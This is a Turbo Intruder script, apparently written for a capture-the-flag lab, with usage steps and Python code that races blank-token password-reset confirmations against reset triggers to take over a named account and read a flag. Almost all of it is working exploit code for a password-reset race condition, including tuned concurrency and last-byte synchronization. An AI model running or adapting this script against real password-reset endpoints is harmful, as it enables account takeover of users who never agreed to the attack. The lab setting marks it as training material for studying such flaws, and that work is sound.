# Turbo Intruder race script for OrbitDesk (race-01-reset-token-null).
#
# How to use:
#   1. Start the lab in vulnerable mode:  make up LAB=race-01
#   2. In Burp, open Repeater and create a POST request to:
#        /api/password-reset/confirm
#      with JSON body:
#        {"email":"priya.nair@brightline.support","token":"","password":"OrbitDesk!Race2026"}
#      (Content-Length is recalculated by the script below.)
#   3. Right-click the request -> Extensions -> Turbo Intruder -> Send to Turbo Intruder.
#   4. Replace the editor content with this script and click Attack.
#   5. Look for HTTP 200 responses showing {"ok":true,...}. Then sign in as
#      priya.nair@brightline.support with OrbitDesk!Race2026 and open
#      /admin/compliance to read the flag.
#
# The script derives both the blank-token confirm flood and the reset-trigger
# requests from the request you send to Turbo Intruder. It uses many concurrent
# connections and last-byte synchronization (Engine.BURP2) so the trigger and
# confirm requests overlap the worker's NULL-token queue window.

TARGET_EMAIL = "priya.nair@brightline.support"
NEW_PASSWORD = "OrbitDesk!Race2026"

# Tune these two values if the first run does not land in the queue window.
WAVES = 14
CONFIRMS_PER_WAVE = 36


def replace_request(req, path, body):
    """Return a copy of req with a new path and JSON body."""
    if isinstance(req, bytes):
        req = req.decode("utf-8", "replace")

    if "\r\n\r\n" in req:
        head = req.split("\r\n\r\n", 1)[0]
    else:
        head = req
    lines = head.split("\r\n")
    first = lines[0].split(" ")
    method = first[0] if len(first) > 0 else "POST"
    version = first[2] if len(first) > 2 else "HTTP/1.1"

    headers = []
    for header in lines[1:]:
        lower = header.lower()
        if lower.startswith("content-length:") or lower.startswith("transfer-encoding:"):
            continue
        headers.append(header)
    headers.append("Content-Length: " + str(len(body.encode("utf-8"))))

    return "\r\n".join([method + " " + path + " " + version] + headers) + "\r\n\r\n" + body


def queueRequests(target, wordlists):
    kwargs = {
        "endpoint": target.endpoint,
        "concurrentConnections": 30,
        "requestsPerConnection": 100,
        "pipeline": False,
    }
    # Engine.BURP2 enables single-packet / last-byte race timing on modern Burp.
    burp2 = getattr(Engine, "BURP2", None)
    if burp2 is not None:
        kwargs["engine"] = burp2
    engine = RequestEngine(**kwargs)

    confirm_body = (
        '{"email": "%s", "token": "", "password": "%s"}'
        % (TARGET_EMAIL, NEW_PASSWORD)
    )
    trigger_body = '{"email": "%s"}' % TARGET_EMAIL
    confirm_request = replace_request(
        target.req, "/api/password-reset/confirm", confirm_body
    )
    trigger_request = replace_request(
        target.req, "/api/password-reset/request", trigger_body
    )

    # Each wave releases one reset trigger alongside many blank-token confirm
    # attempts. The trigger is queued first, so every wave creates a fresh
    # pending row with token_hash = NULL while the flood is already in flight.
    for wave in range(WAVES):
        gate = "race-%d" % wave
        engine.queue(trigger_request, gate=gate)
        for _ in range(CONFIRMS_PER_WAVE):
            engine.queue(confirm_request, gate=gate)
        engine.openGate(gate)

    engine.complete(timeout=120)


def handleResponse(req, interesting):
    response = str(req.response or "")
    if req.status == 200 and '"ok":true' in response.replace(" ", ""):
        print("[!] WIN: blank-token confirm returned HTTP 200")
    table.add(req)
